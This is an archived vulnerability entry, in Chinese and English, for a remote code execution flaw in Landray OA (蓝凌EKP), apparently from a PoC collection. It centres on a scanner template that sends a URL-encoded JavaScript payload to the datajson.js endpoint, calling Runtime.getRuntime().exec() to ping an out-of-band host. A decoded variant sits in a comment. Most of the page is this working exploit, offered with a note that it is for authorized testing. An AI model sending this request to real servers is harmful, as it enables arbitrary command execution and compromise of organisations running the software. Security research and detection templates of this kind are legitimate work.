---
title: 'landray-oa-datajson-rce: Landray OA Datajson RCE'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-datajson-rce.yaml
biupoc_url: https://poc.biu.life/ti/9w6JmYMoZk8LEIQqGP1Ayk3NyDoTrZopz2pKtb5qubR5rBLfBNlmkNbgjJc4d4ZxjJDNzal-ZKKFh9_t19Y
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/landray-oa-datajson-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7992
- https://s4e.io/tools/landray-oa-datajson-remote-code-execution
- https://cn-sec.com/archives/2273341.html
- https://cn-sec.com/archives/2437218.html
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/landray-oa-datajson-rce.yaml
- https://github.com/midisec/pocsuite-poc/blob/main/pocs/landray_oa_rce.py
---

# landray-oa-datajson-rce: Landray OA Datajson RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9w6JmYMoZk8LEIQqGP1Ayk3NyDoTrZopz2pKtb5qubR5rBLfBNlmkNbgjJc4d4ZxjJDNzal-ZKKFh9_t19Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray Office Automation (OA) software, specifically in the "s_bean" component's "sysFormulaSimulateByJS" functionality. This vulnerability allows remote code execution (RCE), enabling attackers to execute arbitrary code on a target system.fofa: app="Landray-OA系统"

## PoC

```yaml
id: landray-oa-datajson-rce

info:
  name: Landray OA Datajson RCE
  author: xpoc
  severity: critical
  verified: true
  description: |-
    Landray Office Automation (OA) software, specifically in the "s_bean" component's "sysFormulaSimulateByJS" functionality. This vulnerability allows remote code execution (RCE), enabling attackers to execute arbitrary code on a target system.
    fofa: app="Landray-OA系统"
  reference:
    - https://github.com/k3sc/Landray-oa-rce-1/blob/main/poc.py
    - https://github.com/hktalent/scan4all/blob/main/pocs_go/landray/Landray_RCE.go
    - https://github.com/zan8in/afrog/v3/blob/main/v2/pocs/afrog-pocs/vulnerability/landray-oa-datajson-rce.yaml
  tags: landray,rce
  created: 2023/06/22

set:
  oob: oob()
  oobHTTP: oob.HTTP
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: GET
      path: /data/sys-common/datajson.js?s_bean=sysFormulaSimulateByJS&script=%66%75%6e%63%74%69%6f%6e%20%74%65%73%74%28%29%7b%20%72%65%74%75%72%6e%20%6a%61%76%61%2e%6c%61%6e%67%2e%52%75%6e%74%69%6d%65%7d%3b%72%3d%74%65%73%74%28%29%3b%72%2e%67%65%74%52%75%6e%74%69%6d%65%28%29%2e%65%78%65%63%28%22%70%69%6e%67%20%2d%63%20%34%20{{oobDNS}}%22%29&type=1
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
  # r2:
  #   request:
  #     method: GET
  #     path: /data/sys-common/datajson.js?s_bean=sysFormulaSimulateByJS&script=function test(){ return java.lang.Runtime};r=test();r.getRuntime().exec("ping {{oobDNS}}")&type=1
  #   expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0() # || r2()
```

独立文件：[`pocs/2025/2025_landray-oa-datajson-rce-landray-oa-datajson-rce.yaml`](../../pocs/2025/2025_landray-oa-datajson-rce-landray-oa-datajson-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-datajson-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/landray-oa-datajson-rce.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/7992
- https://s4e.io/tools/landray-oa-datajson-remote-code-execution
- https://cn-sec.com/archives/2273341.html
- https://cn-sec.com/archives/2437218.html
- https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/landray-oa-datajson-rce.yaml
- https://github.com/midisec/pocsuite-poc/blob/main/pocs/landray_oa_rce.py
